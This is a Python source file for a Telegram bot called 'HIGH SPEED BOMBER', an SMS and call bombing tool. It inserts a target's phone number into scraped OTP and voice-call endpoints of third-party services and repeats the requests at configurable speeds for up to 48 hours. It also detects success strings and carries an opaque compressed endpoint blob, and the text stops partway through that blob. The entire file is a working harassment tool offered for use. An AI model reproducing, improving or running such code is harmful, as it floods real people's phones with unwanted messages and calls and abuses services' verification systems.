#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
HIGH SPEED BOMBER  —  main.py  (v13)

Owner   : Sawan (@UR_SAVAN)
Provide : Bhai Sahab Enjoy

Files used (same folder):
  token.txt        bot token
  services.json    endpoints (sms + call)
  providers.py     optional provider pool
  alive.json       auto-saved live endpoints
"""

import asyncio
import gc
import json
import os
import random
import re
import sys
import time
import traceback
from pathlib import Path

import aiohttp
from aiohttp import TCPConnector, ClientTimeout

try:
    import orjson

    def _json_dumps(o):
        return orjson.dumps(o).decode("utf-8")
except Exception:
    def _json_dumps(o):
        return json.dumps(o)

from aiogram import Bot, Dispatcher, F
from aiogram.filters import Command, CommandStart
from aiogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton,
    ReplyKeyboardRemove, BotCommand, ErrorEvent,
)
from aiogram.exceptions import TelegramBadRequest

BASE = Path(__file__).resolve().parent

OWNER_NAME = "Sawan"
OWNER_HANDLE = "@UR_SAVAN"
TAG = "<b>Sawan</b> · @UR_SAVAN"

# ----------------------------------------------------------------------------
# letter style (small caps)
# ----------------------------------------------------------------------------
_SC = {
    "A": "ᴀ", "B": "ʙ", "C": "ᴄ", "D": "ᴅ", "E": "ᴇ", "F": "ꜰ", "G": "ɢ", "H": "ʜ",
    "I": "ɪ", "J": "ᴊ", "K": "ᴋ", "L": "ʟ", "M": "ᴍ", "N": "ɴ", "O": "ᴏ", "P": "ᴘ",
    "Q": "ǫ", "R": "ʀ", "S": "s", "T": "ᴛ", "U": "ᴜ", "V": "ᴠ", "W": "ᴡ", "X": "x",
    "Y": "ʏ", "Z": "ᴢ",
}


def sc(text):
    """Jᴏɪɴ Tʜᴇ Cʜᴀɴɴᴇʟ style: first letter normal cap, rest small caps."""
    if not text:
        return text
    text = str(text)
    out = []
    i, n = 0, len(text)
    word_start = True
    while i < n:
        ch = text[i]
        if ch == "<":
            j = text.find(">", i)
            if j != -1:
                out.append(text[i:j + 1])
                i = j + 1
                continue
        if ch in ("@", "/"):
            j = i + 1
            while j < n and (text[j].isalnum() or text[j] == "_"):
                j += 1
            out.append(text[i:j])
            i = j
            word_start = False
            continue
        if ch.isalpha() and ch.isascii():
            if word_start:
                out.append(ch.upper())
                word_start = False
            else:
                out.append(_SC.get(ch.upper(), ch))
            i += 1
            continue
        out.append(ch)
        word_start = not (ch.isalnum() or ch == "_")
        i += 1
    return "".join(out)


async def say(m, text, **kwargs):
    try:
        return await m.answer(sc(text), **kwargs)
    except Exception:
        try:
            return await m.answer(str(text)[:3900], **{k: v for k, v in kwargs.items() if k != "parse_mode"})
        except Exception:
            return None


# ----------------------------------------------------------------------------
# config
# ----------------------------------------------------------------------------
SPEEDS = [
    ("SLOW", 5),
    ("NORMAL", 15),
    ("FAST", 40),
    ("TURBO", 90),
    ("HIGH", 180),
    ("EXTREME", 350),
    ("MEGA", 600),
    ("INSANE", 1000),
    ("MAX", 2500),
]

DURATIONS = [
    (60, "1m"), (300, "5m"), (900, "15m"), (1800, "30m"),
    (3600, "1h"), (6 * 3600, "6h"), (24 * 3600, "24h"), (48 * 3600, "48h"),
]

UAS = [
    "okhttp/4.9.0",
    "Dalvik/2.1.0 (Linux; U; Android 12)",
    "Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 11; Redmi Note 9 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0 Mobile Safari/537.36",
]

FAIL_WORDS = (
    "invalid", "error", "wrong", "failed", "fail", "captcha", "too many",
    "not valid", "already sent", "limit exceeded", "try again", "unsupported",
    "denied", "blocked", "expired", "not found", "unauthorized", "required",
    "please enter", "exception", '"success":false', '"success": false',
    '"success":0', '"status":false', '"status":0', '"ok":false', "اشتباه",
)

OK_WORDS = (
    "otp sent", "otp has been", "otp successfully", "verification code",
    "code sent", "sent successfully", '"success":true', '"success": true',
    '"success":1', '"status":true', '"status":1', '"ok":true', "call_id",
    "call initiated", "will call", "call placed", "call in progress",
    "dialing", "calling", "sms sent", "otp send", "sent otp",
    '"status":"success"', '"status": "success"',
)


# ----------------------------------------------------------------------------
# helpers
# ----------------------------------------------------------------------------
def fmt_time(sec):
    sec = int(max(0, sec))
    h, rem = divmod(sec, 3600)
    m, s = divmod(rem, 60)
    if h:
        return f"{h:02d}:{m:02d}:{s:02d}"
    return f"{m:02d}:{s:02d}"


def fmt_num(n):
    try:
        return f"{int(n):,}"
    except Exception:
        return str(n)


def _phone_map(num):
    """{target} {phone} {local} {intl} {cc} {ua} ... sab yahan se bharte hain.

    {target} hamesha 10-digit local number hota hai — lists me 90% endpoints
    local number maangte hain. User 91xxxxxxxxxx bheje ya xxxxxxxxxx, dono chale.
    """
    digits = re.sub(r"\D", "", str(num or ""))
    if len(digits) > 10:
        cc, local = digits[:-10], digits[-10:]
    else:
        cc, local = "91", digits
    full = cc + local
    return {
        "target": local,
        "number": local,
        "num": local,
        "msisdn": local,
        "phone": local,
        "mobile": local,
        "phone_number": local,
        "phonenumber": local,
        "phoneNumber": local,
        "mobile_number": local,
        "mobno": local,
        "p": local,
        "bare": local,
        "local": local,
        "full": full,
        "e164": "+" + full,
        "intl": "+" + full,
        "cc": cc,
        "ua": random.choice(UAS),
    }


def _sub_num(val, num):
    """Recursive placeholder fill (nested dict/list bhi)."""
    if num is None:
        return val
    mp = num if isinstance(num, dict) else _phone_map(num)
    if isinstance(val, str):
        if "{" not in val:
            return val
        s = val
        s = s.replace("{cc}{target}", mp["full"]).replace("{cc}{phone}", mp["full"])
        for k, v in mp.items():
            ph = "{" + k + "}"
            if ph in s:
                s = s.replace(ph, str(v))
        return s
    if isinstance(val, dict):
        return {k: _sub_num(v, mp) for k, v in val.items()}
    if isinstance(val, list):
        return [_sub_num(v, mp) for v in val]
    return val


def _load_token():
    t = os.getenv("BOT_TOKEN", "").strip()
    if t:
        return t
    for name in ("token.txt", "TOKEN.txt", "token"):
        p = BASE / name
        if p.exists():
            try:
                t = p.read_text(encoding="utf-8", errors="ignore").strip()
            except Exception:
                t = ""
            if t:
                return t
    return ""


# ----------------------------------------------------------------------------
# services.json loader (handles several shapes)
# ----------------------------------------------------------------------------
def _extract_list(raw):
    sms, call = [], []
    if isinstance(raw, list):
        for e in raw:
            # bare strings = scraped junk URL lists (20000+ links, no phone field) -> ignore
            if not isinstance(e, dict):
                continue
            kind = str(e.get("type") or e.get("kind") or e.get("mode") or "").lower()
            if "call" in kind or "voice" in kind:
                call.append(e)
            else:
                sms.append(e)
        return sms, call

    if isinstance(raw, dict):
        for k, v in raw.items():
            kl = str(k).lower()
            if isinstance(v, list):
                if "call" in kl or "voice" in kl:
                    call.extend(v)
                elif "sms" in kl or "otp" in kl:
                    sms.extend(v)
                elif kl in ("endpoints", "services", "data", "list", "all", "apis"):
                    s2, c2 = _extract_list(v)
                    sms += s2
                    call += c2
            elif isinstance(v, dict):
                if "call" in kl or "voice" in kl:
                    s2, c2 = _extract_list(v)
                    call += c2 or s2
                elif "sms" in kl or "otp" in kl:
                    s2, c2 = _extract_list(v)
                    sms += s2 or c2
                elif kl in ("endpoints", "services", "data", "list", "all", "apis"):
                    s2, c2 = _extract_list(v)
                    sms += s2
                    call += c2
        return sms, call

    return sms, call


def _as_dict(v):
    if isinstance(v, str):
        try:
            v = json.loads(v)
        except Exception:
            return {}
    return v if isinstance(v, dict) else {}


def _norm_ep(e, kind):
    if not isinstance(e, dict):
        return None

    url = e.get("url") or e.get("endpoint") or e.get("link") or e.get("api") or ""
    url = str(url).strip()
    host_part = url.split("//", 1)[-1].split("/", 1)[0]
    if not url or not url.lower().startswith("http") or "{" in host_part or " " in host_part:
        return None

    params = _as_dict(e.get("params") or e.get("query") or {})

    data, data_key = {}, ""
    for k in ("data", "payload", "json", "body", "form", "post"):
        v = e.get(k)
        if v:
            d = _as_dict(v)
            if d:
                data, data_key = d, k
                break
    enc = "json" if data_key == "json" else "form"

    method = str(e.get("method") or ("POST" if data else "GET")).upper()

    headers = _as_dict(e.get("headers") or e.get("header") or {})
    headers = {str(k): str(v) for k, v in headers.items()}

    cookies = _as_dict(e.get("cookies") or e.get("cookie") or {})
    cookies = {str(k): str(v) for k, v in cookies.items()}

    success = (
        e.get("identifier") or e.get("success") or e.get("success_key")
        or e.get("success_text") or e.get("success_msg") or ""
    )
    success = str(success).lower().strip()
    # junk identifiers from scraped lists ("OtpStatus":"Sent", resendSmsCounter, "1") -> drop
    if len(success) > 24 or any(c in success for c in ('"', "'", ":", "{", "}", "<", ">", "\n")):
        success = ""
    name = e.get("name") or e.get("service") or e.get("app") or e.get("site") or ""

    return {
        "url": str(url).strip(),
        "method": method,
        "params": params,
        "data": data,
        "enc": enc,
        "headers": headers,
        "cookies": cookies,
        "success": success,
        "kind": kind,
        "name": str(name)[:40],
    }


BUILTIN_GZ = (
    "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"
